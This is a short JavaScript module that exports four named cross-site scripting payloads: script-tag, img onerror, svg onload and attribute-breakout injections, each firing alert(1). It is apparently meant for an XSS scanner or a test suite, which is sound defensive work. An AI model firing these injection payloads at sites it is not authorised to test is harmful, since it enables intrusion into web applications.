
module.exports = [
    {
        name: "Basic Script Injection",
        payload: "<script>alert(1)</script>"
    },
    {
        name: "Image Event Injection",
        payload: '<img src=x onerror=alert(1)>'
    },
    {
        name: "SVG Event Injection",
        payload: '<svg onload=alert(1)>'
    },
    {
        name: "Attribute Breakout",
        payload: '"><img src=x onerror=alert(1)>'
    }
];
